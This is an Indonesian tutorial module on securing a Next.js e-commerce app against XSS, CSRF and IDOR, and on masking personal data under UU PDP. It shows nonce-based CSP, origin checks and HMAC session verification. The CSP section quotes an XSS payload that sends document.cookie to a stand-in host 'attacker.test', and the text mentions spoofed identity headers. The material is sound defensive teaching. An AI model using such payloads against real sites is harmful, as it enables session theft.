# Modul 14 · Otorisasi, XSS/CSRF Hardening & UU PDP

> **Track:** Next.js (TypeScript 7 · App Router) · **Bagian III:** Production-ready · **Level:** Menengah · **Estimasi:** ±5 jam  
> **Prasyarat:** Memahami `proxy.ts`, BFF cookie, dan isolasi Data Access Layer pada Modul 13.

Modul ini memandu Anda membangun pertahanan berlapis pada aplikasi Next.js 16.5 App Router agar tahan terhadap injeksi skrip XSS, pemalsuan permintaan CSRF, kebocoran kepemilikan resource antar-pengguna, serta paparan berlebihan data pribadi. Seluruh implementasi langsung memakai pola produksi NusaMarket dengan cryptographic nonce dinamis, validasi origin lengkap, verifikasi cookie sesi bertanda tangan HMAC yang fail-closed, serta masking PII yang ditempatkan secara jujur dalam konteks regulasi UU PDP.

---

## Tujuan pembelajaran

Setelah menyelesaikan modul ini, Anda mampu:

1. Membangun header [Content-Security-Policy (CSP)](../../../05-lampiran/glosarium.md#csp) berbasis cryptographic nonce dinamis di [`src/proxy.ts`](../../../05-lampiran/glosarium.md#proxy-nextjs) untuk `script-src` maupun `style-src` tanpa `'unsafe-inline'`, sekaligus memisahkan security headers statis di `next.config.ts` guna meredam serangan [XSS](../../../05-lampiran/glosarium.md#xss).
2. Mengonfigurasi guard [CSRF](../../../05-lampiran/glosarium.md#csrf) pada [Route Handler](../../../05-lampiran/glosarium.md#route-handler) mutasi dengan membandingkan nilai `parsed.origin` lengkap (skema, host, dan port) terhadap allowlist eksplisit, bukan sekadar `parsed.host`.
3. Menerapkan verifikasi cookie sesi bertanda tangan HMAC (`nusamarket_session`) dengan `resolveSessionSecret()` yang fail-closed di luar environment `development`/`test` serta menolak header identitas palsu buatan client seperti `x-demo-user-id`.
4. Merancang otorisasi gabungan [RBAC](../../../05-lampiran/glosarium.md#rbac) dan [ABAC](../../../05-lampiran/glosarium.md#abac) beserta masking data pribadi (email dan NIK) di server sambil menjelaskan batas kewajiban teknis frontend terhadap [UU PDP](../../../05-lampiran/glosarium.md#uu-pdp) ([UU No. 27 Tahun 2022](https://peraturan.bpk.go.id/Details/229798/uu-no-27-tahun-2022)).
5. Menguji kebijakan keamanan CSP nonce, CSRF origin, autentikasi HMAC, ABAC, dan masking PII secara otomatis memakai Vitest 5 serta mengaudit konfigurasi CSP statis legacy dari Nginx.

---

## Konsep

### Masalah yang diselesaikan

Pada aplikasi e-commerce dan platform editorial seperti NusaMarket, permukaan serangan tidak hanya berasal dari satu lubang tunggal. Halaman artikel review produk menampilkan konten HTML terkurasi serta komentar pengguna yang berisiko menjadi jalur injeksi XSS. Endpoint checkout QRIS sandbox dan pembacaan rincian pesanan menerima request mutasi dengan membawa [HttpOnly cookie](../../../05-lampiran/glosarium.md#httponly-cookie) sesi sehingga rentan disalahgunakan lewat CSRF bila server tidak memverifikasi asal request. Lebih jauh lagi, satu kesalahan kecil pada pengecekan kepemilikan data—misalnya hanya mengecek bahwa pengguna sudah login tanpa mengecek apakah pesanan tersebut miliknya—langsung menciptakan celah Broken Object Level Authorization (BOLA/IDOR) yang membocorkan alamat email, NIK, dan nilai transaksi pelanggan lain.

Sering kali tim mengira pengamanan cukup berhenti pada satu lapis, misalnya memasang cookie `HttpOnly` atau menyembunyikan tombol "Hapus" di UI React. Di dunia nyata, asumsi satu lapis cepat runtuh begitu satu skrip pihak ketiga dikompromikan atau seseorang menembak endpoint HTTP secara langsung menggunakan `curl`. Oleh sebab itu, Modul 14 memperlakukan keamanan sebagai rangkaian gerbang pertahanan berlapis (defense-in-depth):

1. **Pencegahan eksekusi skrip dan injeksi gaya tak dikenal** melalui CSP cryptographic nonce per-request pada `script-src` dan `style-src`.
2. **Pencegahan request lintas-origin tanpa izin** melalui validasi `parsed.origin` lengkap pada setiap Route Handler mutasi yang mengandalkan cookie sesi.
3. **Verifikasi identitas yang tidak dapat dipalsukan client** melalui tanda tangan HMAC-SHA256 pada cookie `nusamarket_session` dengan perbandingan constant-time dan fail-closed secret.
4. **Otorisasi berbasis peran dan kepemilikan resource** (RBAC dan ABAC) tepat sebelum data dikembalikan.
5. **Minimalisasi data pribadi** pada payload respons dan log agar risiko dampak kebocoran berkurang, seraya memisahkan tanggung jawab teknis frontend dari kewajiban hukum pengendali data menurut UU 27/2022.

### Cryptographic Nonce CSP di `src/proxy.ts` dan Header Statis di `next.config.ts`

Mental model paling mudah untuk CSP adalah "daftar tamu bertanda tangan untuk setiap permintaan halaman". Browser secara bawaan mempercayai seluruh tag `<script>` dan `<style>` yang hadir di dalam dokumen HTML. Ketika penyerang berhasil menyelipkan `<script>fetch('https://attacker.test?c=' + document.cookie)</script>` atau menyuntikkan elemen `<style>` untuk melakukan UI redressing atau eksfiltrasi CSS, browser tidak tahu apakah elemen itu berasal dari kode NusaMarket atau hasil injeksi. Header `Content-Security-Policy` membalik aturan bawaan tersebut: browser hanya boleh mengeksekusi script dan menerapkan style yang secara eksplisit diizinkan kebijakan.

Mengapa header CSP statis dengan `'unsafe-inline'` gagal? Karena begitu Anda menulis `script-src 'self' 'unsafe-inline'`, browser kembali mempercayai semua script inline—termasuk script jahat yang berhasil diselipkan penyerang melalui template, markdown parser, atau library pihak ketiga. Mengganti `'unsafe-inline'` dengan **cryptographic nonce** (angka acak sekali pakai yang cukup panjang dan tidak dapat ditebak) memutus jalan pintas itu. Pada setiap request masuk, server membangkitkan nonce baru, menaruhnya pada header `Content-Security-Policy`, dan meneruskannya ke lapisan render Next.js melalui header `x-nonce`. Penyerang tidak dapat menebak nilai nonce request korban, sehingga tag inline tanpa atribut `nonce` yang cocok langsung diblokir browser.

Di arsitektur Next.js 16.5 App Router, tempat yang tepat untuk membangkitkan nilai dinamis per-request adalah [`src/proxy.ts`](../../../05-lampiran/glosarium.md#proxy-nextjs) (pengganti `middleware.ts` pada versi sebelumnya). Header lain yang nilainya selalu sama untuk semua request—seperti `X-Content-Type-Options: nosniff`, `Referrer-Policy: strict-origin-when-cross-origin`, `X-Frame-Options: DENY`, dan `Permissions-Policy`—tidak perlu dihitung ulang di setiap request dan lebih efisien ditaruh pada fungsi `headers()` di `next.config.ts`. Pemisahan ini membuat beban pemrosesan per-request tetap ringan sambil menjaga aturan statis berlaku konsisten, termasuk pada aset statis.

Diagram berikut menunjukkan alur request dari browser melewati `src/proxy.ts`, konfigurasi statis `next.config.ts`, hingga pemeriksaan CSRF, autentikasi HMAC, ABAC, dan masking PII pada Route Handler:

```mermaid
flowchart TD
    Req["Request masuk (Browser)"] --> Proxy["src/proxy.ts (bangkitkan nonce UUID base64)"]
    Proxy -->|"Set x-nonce dan CSP header"| Next["App Router (RSC / Route Handler)"]
    Next -->|"Header statis next.config.ts"| Sec["nosniff, Referrer-Policy, X-Frame-Options"]
    Next -->|"POST /api/v1/orders"| Origin{"isAllowedOrigin (parsed.origin lengkap)"}
    Origin -->|"Tidak cocok / hilang"| R403Origin["HTTP 403 CSRF origin ditolak"]
    Origin -->|"Cocok allowlist"| Auth{"verifySessionToken (HMAC fail-closed)"}
    Auth -->|"Tidak valid / kedaluwarsa"| R401["HTTP 401 Unauthorized"]
    Auth -->|"Valid"| ABAC{"canAccessOrder (RBAC + ownerId)"}
    ABAC -->|"Bukan pemilik / admin"| R403Abac["HTTP 403 Akses ditolak"]
    ABAC -->|"Diizinkan"| Mask["Masking email + NIK (UU PDP)"]
    Mask --> R200["HTTP 200 JSON DTO aman"]
```

Perhatikan pula dua direktif tambahan penting pada `buildCspHeader(nonce)`:

- **`'strict-dynamic'` pada `script-src`**: memberi tahu browser modern bahwa script tepercaya yang sudah membawa nonce valid diizinkan memuat script turunannya secara dinamis (misalnya chunk bundle hasil code splitting Next.js atau loader analitik), sementara daftar domain lama pada `'self'` diabaikan untuk eksekusi script di browser yang mendukung CSP Level 3.
- **`object-src 'none'`, `base-uri 'self'`, dan `frame-ancestors 'none'`**: menutup vektor serangan klasik lewat plugin `<object>`, pembajakan tag `<base href="...">` yang membelokkan URL relatif script, serta clickjacking lewat `<iframe>` lintas situs (berfungsi sebagai penerus modern `X-Frame-Options: DENY`).

### Trade-off `style-src` Nonce Ketat vs Style Inline Pihak Ketiga

Pada implementasi NusaMarket di `kode/src/lib/security-policy.ts`, `buildCspHeader(nonce)` menerapkan cryptographic nonce ketat **pada `script-src` DAN `style-src` sekaligus tanpa `'unsafe-inline'`**:

```text
default-src 'self'; script-src 'self' 'nonce-<nilai>' 'strict-dynamic'; style-src 'self' 'nonce-<nilai>'; img-src 'self' data: blob:; object-src 'none'; base-uri 'self'; frame-ancestors 'none'
```

Keputusan meniadakan `'unsafe-inline'` di `style-src` membawa perlindungan nyata. Meski banyak tim menganggap CSS "tidak berbahaya", injeksi `<style>` dapat dipakai untuk melakukan serangan *CSS exfiltration* (membaca nilai token sensitif di atribut HTML memakai selektor atribut dan `background-image: url(...)`), mengubah tampilan tombol persetujuan checkout secara menipu, atau menyembunyikan peringatan keamanan.

Namun, kebijakan `style-src 'self' 'nonce-<nilai>'` tanpa `'unsafe-inline'` memiliki trade-off operasional yang harus Anda pahami sejak awal:

1. **Atribut `style="..."` inline pada DOM ikut diblokir.** Banyak library UI, editor WYSIWYG artikel editorial, library grafik, atau widget pembayaran pihak ketiga masih menyisipkan atribut `style` dinamis maupun menyuntikkan elemen `<style>` saat runtime tanpa mengetahui nilai `nonce` per-request.
2. **Dampak pada SSR dan caching halaman publik.** Karena setiap response harus memuat nonce unik agar aman, halaman yang membutuhkan penyisipan nonce pada `<script>` maupun `<style>` tidak dapat di-cache secara statis sebagai satu berkas HTML bersama di CDN publik tanpa mekanisme injeksi dinamis per-request di edge/proxy. Untuk katalog produk SEO-critical di NusaMarket, tim perlu menilai rute mana yang memakai rendering dinamis ber-nonce dan bagaimana aset CSS eksternal statis (`.css` di bawah `'self'`) tetap di-cache agresif di CDN.
3. **Mitigasi pragmatis tanpa membuka lubang besar.** Gunakan utility CSS build-time seperti Tailwind CSS 4 yang dikompilasi menjadi stylesheet statis di bawah `'self'`, teruskan `nonce` ke loader runtime yang memang mendukungnya, atau bila Anda terpaksa berintegrasi dengan widget pihak ketiga yang tidak bisa dimodifikasi, batasi kelonggaran menggunakan `style-src-attr` terpisah atau nonce/hash khusus hanya pada rute widget tersebut—bukan melemahkan `style-src` di seluruh aplikasi. Jangan pernah langsung menyerah dengan menaruh `'unsafe-inline'` di `script-src` maupun `style-src` secara global.

### Pertahanan CSRF: `parsed.origin` Lengkap vs `parsed.host` dan Peran `SameSite` Cookie

Serangan CSRF memanfaatkan cara kerja browser yang otomatis melampirkan cookie ke request menuju domain target, bahkan ketika request tersebut dipicu dari halaman milik penyerang (`https://evil.example`). Jika sebuah form tersembunyi di situs penyerang mengirim `POST` ke `https://nusamarket.test/api/v1/orders`, browser tetap membawa cookie `nusamarket_session` korban bila atribut cookie maupun guard server tidak memblokirnya.

Atribut [`SameSite=Lax`](../../../05-lampiran/glosarium.md#samesite-cookie) pada cookie sesi (dibahas di Modul 13) sudah memutus sebagian besar serangan CSRF klasik untuk request `POST` lintas situs. Namun, mengandalkan `SameSite` saja tidak cukup dalam arsitektur defense-in-depth karena dua alasan. Pertama, *same-site* tidak sama dengan *same-origin*: `https://blog-promo.nusamarket.test` dan `https://nusamarket.test` berada dalam satu *site* (`nusamarket.test`), sehingga cookie `SameSite` tetap ikut terkirim bila salah satu subdomain dikompromikan. Kedua, perbedaan skema (`http://` vs `https://`) atau perbedaan port (`:3000` vs `:8080`) di lingkungan staging/lokal tetap merupakan origin berbeda menurut [Same-Origin Policy (SOP)](../../../05-lampiran/glosarium.md#sop).

Di Next.js 16, [Server Actions](../../../05-lampiran/glosarium.md#server-actions) secara bawaan memeriksa kesesuaian header `Origin` terhadap `Host` (atau `x-forwarded-host`). Sebaliknya, pada [Route Handler](../../../05-lampiran/glosarium.md#route-handler) (`route.ts`), pemeriksaan tersebut tidak dijalankan otomatis oleh framework—Anda wajib memverifikasinya secara eksplisit sebelum membaca body atau menjalankan mutasi.

Perhatikan mengapa `isAllowedOrigin(request, allowedOrigins)` di `kode/src/lib/security-policy.ts` membandingkan **`parsed.origin` lengkap**, bukan hanya `parsed.host`:

- `new URL('http://nusamarket.test').host` menghasilkan `'nusamarket.test'`.
- `new URL('https://nusamarket.test').host` **juga** menghasilkan `'nusamarket.test'`.
- `new URL('http://nusamarket.test').origin` menghasilkan `'http://nusamarket.test'`.
- `new URL('https://nusamarket.test').origin` menghasilkan `'https://nusamarket.test'`.

Jika kode Anda hanya membandingkan `parsed.host`, penyerang yang memicu request dari halaman `http://nusamarket.test` (downgrade skema) atau dari port layanan berbeda di server yang sama (`http://localhost:9999` saat allowlist hanya mengizinkan `http://localhost:3000` jika hanya `hostname` yang dicek) dapat lolos pemeriksaan. Membandingkan `parsed.origin` terhadap allowlist origin kanonis (`skema + host + port`) menutup celah downgrade skema maupun lintas port sekaligus menolak nilai `Origin: null` (seperti dari `iframe sandbox` atau `file://`) karena `new URL('null')` melempar error dan fungsi langsung mengembalikan `false`.

```mermaid
sequenceDiagram
    participant Attacker as Situs Asing / Downgrade (http://nusamarket.test)
    participant Browser as Browser Korban
    participant Route as POST /api/v1/orders
    Attacker->>Browser: Picu form/fetch lintas-origin
    Browser->>Route: POST + Cookie: nusamarket_session=... + Origin: http://nusamarket.test
    Route->>Route: isAllowedOrigin() membandingkan parsed.origin lengkap
    Note over Route: 'http://nusamarket.test' != 'https://nusamarket.test'
    Route-->>Browser: HTTP 403 { error: 'CSRF origin ditolak.' }
```

### Autentikasi Cookie Sesi HMAC Fail-Closed dan Otorisasi RBAC/ABAC

Di banyak kode prototipe atau workshop lama, Route Handler sering membaca identitas pengguna dari header seperti `x-demo-user-id`. Pola ini sangat berbahaya begitu terbawa ke staging atau production: header HTTP biasa sepenuhnya berada di bawah kendali client. Siapa pun dapat mengirim `x-demo-user-id: cust-1` atau `x-role: MERCHANT_ADMIN` untuk menyamar sebagai pelanggan lain atau administrator toko.

Pada implementasi NusaMarket di modul ini, `POST /api/v1/orders` **tidak lagi mempercayai** header `x-demo-user-id`. Satu-satunya sumber identitas aktor adalah cookie sesi bertanda tangan HMAC-SHA256 `nusamarket_session` yang diverifikasi melalui `verifySessionToken(token)`. Ada tiga prinsip kriptografi dan operasional penting di dalamnya:

1. **Secret yang fail-closed (`resolveSessionSecret`).** Bila `SESSION_SECRET` tidak diisi melalui parameter eksplisit maupun `process.env.SESSION_SECRET`, fallback lokal hanya diizinkan ketika `NODE_ENV` bernilai `'development'` atau `'test'`. Di luar dua lingkungan tersebut—misalnya `production` atau nilai kosong yang tidak dikenali—fungsi langsung melempar `Error`. Prinsip *fail-closed* memastikan server lebih baik menolak beroperasi daripada berjalan dengan secret hardcoded yang bisa ditebak publik dari repository.
2. **Perbandingan tanda tangan constant-time (`timingSafeEqual`).** Sebelum membandingkan tanda tangan menggunakan `timingSafeEqual(sigBuf, expBuf)`, panjang buffer diverifikasi sama terlebih dahulu. Ini mencegah *timing attack* di mana penyerang mengukur perbedaan mikrodetik eksekusi perbandingan string karakter demi karakter untuk merekonstruksi HMAC yang sah.
3. **Validasi klaim dan masa berlaku (`exp <= nowMs`).** Payload JSON yang telah didekode dari `base64url` tetap diperiksa keberadaan `userId`, `role`, tipe angka `exp`, serta apakah token sudah kedaluwarsa. Kegagalan di salah satu tahap menghasilkan `null`, yang diterjemahkan Route Handler menjadi respons `401 Unauthorized`.

Setelah identitas terjamin (`401` sudah dilewati), barulah lapisan **otorisasi** bekerja. Bedakan dua istilah yang saling melengkapi:

- **RBAC (Role-Based Access Control)** menjawab *"peran apa yang boleh mengakses fitur ini?"* Contoh peran NusaMarket adalah `GUEST`, `CUSTOMER`, `EDITOR`, dan `MERCHANT_ADMIN`. Seorang `EDITOR` artikel review tidak berhak membaca rincian pesanan pembayaran pelanggan.
- **ABAC (Attribute-Based Access Control)** menjawab *"apakah aktor ini berhak atas objek spesifik ini?"* Pada `canAccessOrder(actor, order)`, peran `CUSTOMER` memang diizinkan membaca pesanan, tetapi **hanya** jika `actor.userId === order.ownerId`. Peran `MERCHANT_ADMIN` diizinkan mengakses pesanan lintas pelanggan untuk kebutuhan operasional toko. Bila pemeriksaan ABAC gagal, server mengembalikan `403 Forbidden` (pengguna terautentikasi, namun tidak berwenang atas resource tersebut).

### Minimalisasi Data, Masking PII, dan Batas Kewajiban UU PDP

[UU No. 27 Tahun 2022 tentang Pelindungan Data Pribadi (UU PDP)](https://peraturan.bpk.go.id/Details/229798/uu-no-27-tahun-2022) menetapkan prinsip pemrosesan data pribadi yang terbatas, spesifik, sah secara hukum, dan transparan. Di lapisan aplikasi web, dua aturan praktis langsung menyentuh kode yang Anda tulis:

1. **Jangan mengirim data pribadi utuh bila layar tidak membutuhkannya.** Jika halaman konfirmasi pesanan atau tabel audit internal hanya membutuhkan indikator akun dan empat digit terakhir NIK untuk pencocokan visual, lakukan masking di **server** (dalam [Data Access Layer](../../../05-lampiran/glosarium.md#data-access-layer) atau Route Handler) sebelum data terserialisasi menjadi JSON atau payload [RSC](../../../05-lampiran/glosarium.md#rsc). Melakukan masking di React client component tidak berguna karena payload mentah tetap terbaca lewat tab Network DevTools maupun respons RSC ter-serialisasi.
2. **Jangan menaruh PII pada URL query string, `localStorage`, atau log console.** Query string tersimpan di riwayat browser, log reverse proxy, dan header `Referer`. Nilai Rupiah pesanan (`totalIdr`) boleh dikirim sebagai integer untuk diformat via `Intl.NumberFormat('id-ID', ...)`, tetapi NIK dan alamat email penuh tidak boleh bocor ke log observabilitas.

> [!NOTE]
> **Kejujuran regulasi:** Masking email dan NIK di frontend atau di respons API **tidak otomatis** memenuhi seluruh kewajiban hukum UU PDP. UU No. 27 Tahun 2022 mencakup kewajiban hukum dan tata kelola yang jauh lebih luas—termasuk dasar pemrosesan dan persetujuan eksplisit (consent), pencatatan aktivitas pemrosesan (RoPA), hak subjek data untuk mengakses/memperbaiki/menghapus data, masa retensi dan pemusnahan aman, enkripsi data saat disimpan (*at rest*) dan dikirim (*in transit*), perjanjian pemrosesan data dengan vendor pihak ketiga, serta kewajiban notifikasi kegagalan pelindungan data dalam batas waktu hukum (3 × 24 jam). Tim engineering harus memandang masking PII sebagai salah satu kontrol teknis minimalisasi data yang bekerja bersama backend, tim keamanan, dan fungsi legal/DPO.

### Legacy Bridge Note

Banyak aplikasi Next.js di Indonesia masih sedang bermigrasi dari arsitektur **Pages Router (`pages/`)** menuju App Router Next.js 16.5. Pola keamanan lama yang paling sering ditemui meliputi:

- **Header CSP statis dengan `'unsafe-inline'` di `nginx.conf`.** Pada era Pages Router lama, tim sering menyalin satu baris `add_header Content-Security-Policy "default-src 'self'; script-src 'self' 'unsafe-inline' 'unsafe-eval';"` di Nginx agar script hydration bawaan Next.js tetap jalan. Pendekatan ini mempermudah deployment, tetapi mematikan hampir seluruh perlindungan XSS. Di Next.js 16 App Router, pindahkan generasi CSP dinamis ke `src/proxy.ts` sehingga setiap request mendapatkan nonce unik tanpa `'unsafe-inline'` maupun `'unsafe-eval'`, sementara Nginx cukup meneruskan header dari upstream (tanpa menimpa `Content-Security-Policy` menjadi statis).
- **HOC autentikasi di `getInitialProps`.** Membungkus halaman `pages/` dengan HOC `withAuth` yang membaca cookie atau memanggil `getInitialProps` membuat pemeriksaan akses rawan terlewat pada perpindahan route client-side dan sering menyampur logika otorisasi dengan kode browser. Di App Router, pindahkan verifikasi sesi fail-closed ke Data Access Layer `"server-only"` serta Route Handler/Server Action, dan perlakukan `src/proxy.ts` hanya untuk nonce/header serta redirect optimistik.
- **`middleware.ts` ke `proxy.ts`.** Konvensi lama `middleware.ts` digantikan oleh `proxy.ts` di Next.js 16 agar lebih eksplisit bahwa lapisan tersebut bertindak sebagai perantara jaringan tipis sebelum rendering—bukan tempat melakukan caching database atau menggantikan pemeriksaan otorisasi di endpoint/DAL.
- **`_error.tsx` lama yang membocorkan detail stack.** Halaman error legacy sering mencetak pesan error mentah atau properti request ke UI. Pada App Router, pastikan respons error API (seperti `401`/`403` di Route Handler) hanya mengembalikan pesan ringkas yang aman tanpa membocorkan nilai token, header, maupun secret environment.

---

## Praktik

Pada bagian ini kita menelusuri implementasi nyata yang sudah tersedia dan teruji di direktori `./kode/` (Next.js `16.5.1`, React `19.3.1`, TypeScript `7.0.2` strict, dan Vitest `5.1.2`). Setiap potongan berkas di bawah ini disalin verbatim agar Anda dapat mencocokkannya baris demi baris dengan file proyek.

### Langkah 1 · Header keamanan statis di `next.config.ts`

Langkah pertama adalah mengunci security headers yang nilainya konstan untuk setiap rute melalui fungsi `headers()` di `next.config.ts`. Kita tidak meletakkan `Content-Security-Policy` di sini karena CSP membutuhkan cryptographic nonce unik pada setiap request.

```ts
// File: next.config.ts
import type { NextConfig } from 'next';

const nextConfig: NextConfig = {
  reactStrictMode: true,
  async headers() {
    return [
      {
        source: '/(.*)',
        headers: [
          { key: 'X-Content-Type-Options', value: 'nosniff' },
          { key: 'Referrer-Policy', value: 'strict-origin-when-cross-origin' },
          { key: 'X-Frame-Options', value: 'DENY' },
          { key: 'Permissions-Policy', value: 'camera=(), microphone=(), geolocation=()' },
        ],
      },
    ];
  },
};

export default nextConfig;
```

Empat header di atas menutup celah klasik dengan biaya runtime nol: `nosniff` mencegah browser menebak ulang tipe MIME file unggahan, `strict-origin-when-cross-origin` membatasi bocornya path URL sensitif pada header `Referer` lintas origin, `X-Frame-Options: DENY` melindungi browser lama dari clickjacking berdampingan dengan `frame-ancestors 'none'` di CSP, dan `Permissions-Policy` mematikan akses kamera, mikrofon, serta geolokasi yang tidak dibutuhkan oleh katalog e-commerce.

### Langkah 2 · Membangkitkan nonce per-request di `src/proxy.ts`

Selanjutnya, `src/proxy.ts` mencegat setiap request masuk, membuat nonce acak berbasis `crypto.randomUUID()` yang di-encode ke `base64`, menyusun header CSP memakai `buildCspHeader(nonce)`, lalu menyuntikkan baik `x-nonce` maupun `Content-Security-Policy` ke request headers (agar dapat dibaca oleh Server Component bila diperlukan) serta response headers (agar ditegakkan oleh browser).

```ts
// File: src/proxy.ts
import { NextResponse, type NextRequest } from 'next/server';
import { buildCspHeader } from './lib/security-policy';

export function proxy(request: NextRequest) {
  const nonce = Buffer.from(crypto.randomUUID()).toString('base64');
  const cspHeader = buildCspHeader(nonce);

  const requestHeaders = new Headers(request.headers);
  requestHeaders.set('x-nonce', nonce);
  requestHeaders.set('Content-Security-Policy', cspHeader);

  const response = NextResponse.next({
    request: { headers: requestHeaders },
  });
  response.headers.set('Content-Security-Policy', cspHeader);
  response.headers.set('x-nonce', nonce);
  return response;
}
```

Perhatikan bagaimana `new Headers(request.headers)` menyalin header asli terlebih dahulu sebelum menambahkan `x-nonce` dan `Content-Security-Policy`. Di pengujian unit, kita juga dapat mengimpor fungsi `proxy` secara langsung dan memberinya instance `NextRequest` untuk memverifikasi bahwa dua request berturut-turut selalu memperoleh nonce berbeda.

### Langkah 3 · Kebijakan keamanan terpusat di `src/lib/security-policy.ts`

Seluruh primitif keamanan inti dikumpulkan pada satu modul murni `src/lib/security-policy.ts`: resolusi secret fail-closed, ekstraksi cookie, penandatanganan serta verifikasi token sesi HMAC-SHA256, builder CSP nonce ketat untuk `script-src` dan `style-src`, validator `parsed.origin` lengkap, pemeriksaan RBAC/ABAC `canAccessOrder`, serta helper masking email dan NIK.

```ts
// File: src/lib/security-policy.ts
import { createHmac, timingSafeEqual } from 'node:crypto';

export type NusaRole = 'GUEST' | 'CUSTOMER' | 'EDITOR' | 'MERCHANT_ADMIN';

export const SESSION_COOKIE_NAME = 'nusamarket_session';

export interface SessionClaims {
  readonly userId: string;
  readonly role: NusaRole;
  readonly exp: number;
}

export interface ActorContext {
  readonly userId: string;
  readonly role: NusaRole;
}

export interface OrderRecord {
  readonly id: string;
  readonly ownerId: string;
  readonly customerEmail: string;
  readonly customerNik: string;
  readonly totalIdr: number;
}

const LOCAL_DEV_FALLBACK_SECRET = 'nusamarket-m14-dev-only-secret-do-not-use-in-prod';

export function resolveSessionSecret(explicitSecret?: string): string {
  if (explicitSecret && explicitSecret.length > 0) {
    return explicitSecret;
  }
  const envSecret = process.env.SESSION_SECRET;
  if (envSecret && envSecret.length > 0) {
    return envSecret;
  }
  const nodeEnv = process.env.NODE_ENV;
  if (nodeEnv === 'development' || nodeEnv === 'test') {
    return LOCAL_DEV_FALLBACK_SECRET;
  }
  throw new Error('SESSION_SECRET wajib dikonfigurasi di luar environment development/test.');
}

export function extractCookieValue(cookieHeader: string | null, name: string): string | undefined {
  if (!cookieHeader) return undefined;
  for (const segment of cookieHeader.split(';')) {
    const [key, ...rest] = segment.trim().split('=');
    if (key === name) {
      return rest.join('=');
    }
  }
  return undefined;
}

export function signSessionToken(claims: SessionClaims, secret?: string): string {
  const resolved = resolveSessionSecret(secret);
  const payload = Buffer.from(JSON.stringify(claims), 'utf8').toString('base64url');
  const sig = createHmac('sha256', resolved).update(payload).digest('base64url');
  return `${payload}.${sig}`;
}

export function verifySessionToken(
  token: string | undefined,
  secret?: string,
  nowMs = Date.now(),
): SessionClaims | null {
  if (!token) return null;
  const parts = token.split('.');
  if (parts.length !== 2) return null;
  const [payload, sig] = parts;
  if (!payload || !sig) return null;

  const resolved = resolveSessionSecret(secret);
  const expected = createHmac('sha256', resolved).update(payload).digest('base64url');
  const sigBuf = Buffer.from(sig);
  const expBuf = Buffer.from(expected);
  if (sigBuf.length !== expBuf.length || !timingSafeEqual(sigBuf, expBuf)) {
    return null;
  }

  try {
    const parsed = JSON.parse(Buffer.from(payload, 'base64url').toString('utf8')) as SessionClaims;
    if (!parsed.userId || !parsed.role || typeof parsed.exp !== 'number' || parsed.exp <= nowMs) {
      return null;
    }
    return parsed;
  } catch {
    return null;
  }
}

export function buildCspHeader(nonce: string): string {
  return [
    "default-src 'self'",
    `script-src 'self' 'nonce-${nonce}' 'strict-dynamic'`,
    `style-src 'self' 'nonce-${nonce}'`,
    "img-src 'self' data: blob:",
    "object-src 'none'",
    "base-uri 'self'",
    "frame-ancestors 'none'",
  ].join('; ');
}

export function isAllowedOrigin(
  request: Request,
  allowedOrigins: readonly string[],
): boolean {
  const origin = request.headers.get('origin');
  if (!origin) return false;
  try {
    const parsed = new URL(origin);
    return allowedOrigins.includes(parsed.origin);
  } catch {
    return false;
  }
}

export function canAccessOrder(actor: ActorContext, order: OrderRecord): boolean {
  if (actor.role === 'MERCHANT_ADMIN') return true;
  if (actor.role === 'CUSTOMER') return actor.userId === order.ownerId;
  return false;
}

export function maskEmail(email: string): string {
  const [local, domain] = email.split('@');
  if (!local || !domain) return '***';
  const visible = local.slice(0, 2);
  return `${visible}***@${domain}`;
}

export function maskNik(nik: string): string {
  if (nik.length < 4) return '****';
  return `${'*'.repeat(nik.length - 4)}${nik.slice(-4)}`;
}
```

Beberapa detail halus layak diperhatikan pada modul ini. Pertama, `extractCookieValue` menggunakan `rest.join('=')` alih-alih mengambil elemen indeks ke-1 saja agar nilai cookie yang mengandung karakter `=` (misalnya encoding base64) tidak terpotong. Kedua, `buildCspHeader` menyertakan `'nonce-${nonce}'` di `script-src` **dan** `style-src` tanpa `'unsafe-inline'`. Ketiga, `isAllowedOrigin` selalu mengembalikan `false` saat header `origin` tidak ada atau tidak valid di-parse oleh `new URL(origin)`, sehingga fungsi bersifat fail-closed.

### Langkah 4 · Route Handler terlindungi di `src/app/api/v1/orders/route.ts`

Route Handler `POST /api/v1/orders` merangkai seluruh penjaga secara berurutan dari yang paling murah dan terluar menuju data bisnis: validasi origin CSRF (`403`), verifikasi cookie sesi HMAC (`401`), pemeriksaan ABAC (`403`), lalu proyeksi JSON berisi email dan NIK yang sudah di-mask.

```ts
// File: src/app/api/v1/orders/route.ts
import { NextResponse } from 'next/server';
import {
  canAccessOrder,
  extractCookieValue,
  isAllowedOrigin,
  maskEmail,
  maskNik,
  type OrderRecord,
  SESSION_COOKIE_NAME,
  verifySessionToken,
} from '../../../../lib/security-policy';

const SAMPLE_ORDER: OrderRecord = {
  id: 'ORD-NM-88',
  ownerId: 'cust-1',
  customerEmail: 'rina.wijaya@nusamarket.test',
  customerNik: '3273010101950001',
  totalIdr: 170000,
};

const ALLOWED_ORIGINS: readonly string[] = [
  'https://nusamarket.test',
  'http://127.0.0.1:3000',
  'http://localhost:3000',
];

export async function POST(request: Request): Promise<Response> {
  if (!isAllowedOrigin(request, ALLOWED_ORIGINS)) {
    return NextResponse.json({ error: 'CSRF origin ditolak.' }, { status: 403 });
  }

  const token = extractCookieValue(request.headers.get('cookie'), SESSION_COOKIE_NAME);
  const claims = verifySessionToken(token);
  if (!claims) {
    return NextResponse.json({ error: 'Unauthorized: cookie sesi tidak valid.' }, { status: 401 });
  }

  if (!canAccessOrder({ userId: claims.userId, role: claims.role }, SAMPLE_ORDER)) {
    return NextResponse.json({ error: 'Akses pesanan ditolak (ABAC).' }, { status: 403 });
  }

  return NextResponse.json({
    id: SAMPLE_ORDER.id,
    totalIdr: SAMPLE_ORDER.totalIdr,
    customerEmailMasked: maskEmail(SAMPLE_ORDER.customerEmail),
    customerNikMasked: maskNik(SAMPLE_ORDER.customerNik),
  });
}
```

Perhatikan urutan pengecekan dan ketiadaan pembacaan `x-demo-user-id`: meskipun penyerang mengirim header `x-demo-user-id: cust-1` dari origin resmi `https://nusamarket.test`, handler tetap mengembalikan `401 Unauthorized` karena tidak ada cookie `nusamarket_session` bertanda tangan HMAC yang sah. Selain itu, `totalIdr` disimpan sebagai integer Rupiah (`170000`) sehingga di UI nanti dapat diformat aman tanpa galat floating-point melalui `new Intl.NumberFormat('id-ID', { style: 'currency', currency: 'IDR', minimumFractionDigits: 0 }).format(totalIdr)` (menghasilkan `Rp 170.000`).

### Langkah 5 · Halaman entry App Router dan pengujian terotomatisasi

